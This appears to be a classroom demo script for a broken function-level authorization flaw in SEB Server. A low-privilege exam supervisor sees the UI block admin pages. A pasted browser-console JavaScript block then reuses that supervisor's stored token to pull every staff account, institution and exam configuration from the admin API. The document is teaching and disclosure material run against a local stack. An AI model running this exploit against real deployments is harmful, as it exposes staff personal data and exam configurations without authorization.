# Manual (UI-only) Live Demo — Broken Function-Level Authorization (VULN-01)

No scripts, no terminal — everything happens in the browser. Works because the SEB GUI and its
REST API are served from the **same origin** (`http://localhost`), so the DevTools console can call
the API with the logged-in user's own token.

> Local demo stack only. Make sure it's running: open `http://localhost/login` (should show the login page).

---

## Prep (once, ~1 min) — create the junior proctor as super-admin
1. Go to `http://localhost`, log in as **super-admin / admin**.
2. Left menu → **User Account** → **Add** (top right).
3. Fill in:
   - **Institution:** pick the default institution
   - **First / Surname:** e.g. `Demo` / `Proctor`
   - **Username:** `proctor`
   - **Password / Confirm:** `Supervisor@123`
   - **User Role:** **Exam Supervisor** (the lowest role)
4. **Save.**
5. Top-right **Profile → Log out**.

*(Optional, for a richer roster: also create 3–4 more accounts — Exam Admin / Exam Supervisor — so the
leak in Act 2 shows a full staff list.)*

---

## ACT 1 — "The UI looks locked down" (~1 min)
1. Log in as the proctor: **proctor / Supervisor@123**.
2. Note the left menu only shows **Exams** and **Monitor** — admin pages are hidden for this role.
3. In the **address bar**, type **`localhost/user-account`** (or `localhost/institution`) and press Enter.
4. The app shows:  **"403 — You are not allowed to view this page."**

> Say to the class: *"This account is a plain invigilator. The UI won't even let it open the user list.
> Looks completely locked down, right?"*

**Point out the token** (sets up Act 2): press **F12** → **Application** tab → **Local Storage** →
`http://localhost` → notice **`auth___sebAccessToken`** and that there are **0 cookies**. The session
token is sitting in JavaScript-readable storage.

---

## ACT 2 — "The API tells a different story" (~2 min)
Still logged in as the proctor, open the DevTools **Console** tab and paste this block, then press Enter:

```js
// The proctor's OWN token — the UI just refused to show this data.
const raw = localStorage.getItem('auth___sebAccessToken');
let t; try { t = JSON.parse(raw).access_token; } catch (e) { t = raw; }
const api = p => fetch('/api/admin-api/v1' + p, { headers: { Authorization: 'Bearer ' + t } });

async function show(path, pick) {
  const r = await api(path);
  let d = {}; try { d = await r.clone().json(); } catch (e) {}
  const style = r.status === 200 ? 'color:#f87171;font-weight:bold' : 'color:#22c55e;font-weight:bold';
  console.log('%c' + path + '  ->  HTTP ' + r.status + (r.status === 200 ? '   LEAKED' : '   blocked'), style);
  const rows = d.content || (Array.isArray(d) ? d : []);
  if (rows.length && pick) console.table(rows.map(pick));
}

(async () => {
  await show('/useraccount',        u => ({ username: u.username, name: (u.name||'')+' '+(u.surname||''), roles: (u.userRoles||[]).join(','), inst: u.institutionId }));
  await show('/institution',        i => ({ id: i.id, name: i.name, active: i.active }));
  await show('/configuration-node', c => ({ id: c.id, name: c.name, type: c.type }));
  await show('/certificate');   // contrast — this one is correctly blocked
})();
```

What the class sees:
- `/useraccount` → **HTTP 200 LEAKED** + a `console.table` of **every staff account** (usernames, names, roles, institutions).
- `/institution` → **200**, every institution.
- `/configuration-node` → **200**, every SEB exam/connection config.
- `/certificate` → **403 blocked** — proving the enforcement is *inconsistent* (so it's a bug, not a deliberate policy).

> Say to the class: *"Same account. Same browser tab. The UI said 403 — but the backend handed a
> TA-level user the entire platform's roster and exam configuration with one line of JavaScript."*

### One-line takeaway
**A `403` in the UI is security theatre. Authorization has to be enforced at the API — SEB Server
enforces it only in the Vue frontend, so any logged-in user bypasses it with a single HTTP call.**

### Why not "change a grade"?
SEB Server stores exam *configuration and monitoring* data — scores/pass-fail live in the LMS, not here —
and this flaw is **read-only** (writes return `403`). The honest, provable impact is **mass data
disclosure**: every staff identity + every exam config, i.e. a privacy breach and perfect reconnaissance.

---

## Reset (optional)
As super-admin, go to **User Account**, search `proctor` (and any seeded names), and deactivate/delete them.
Or recreate a clean stack: in `seb-server-setup/docker/demo` run `docker compose down -v && docker compose up -d`.
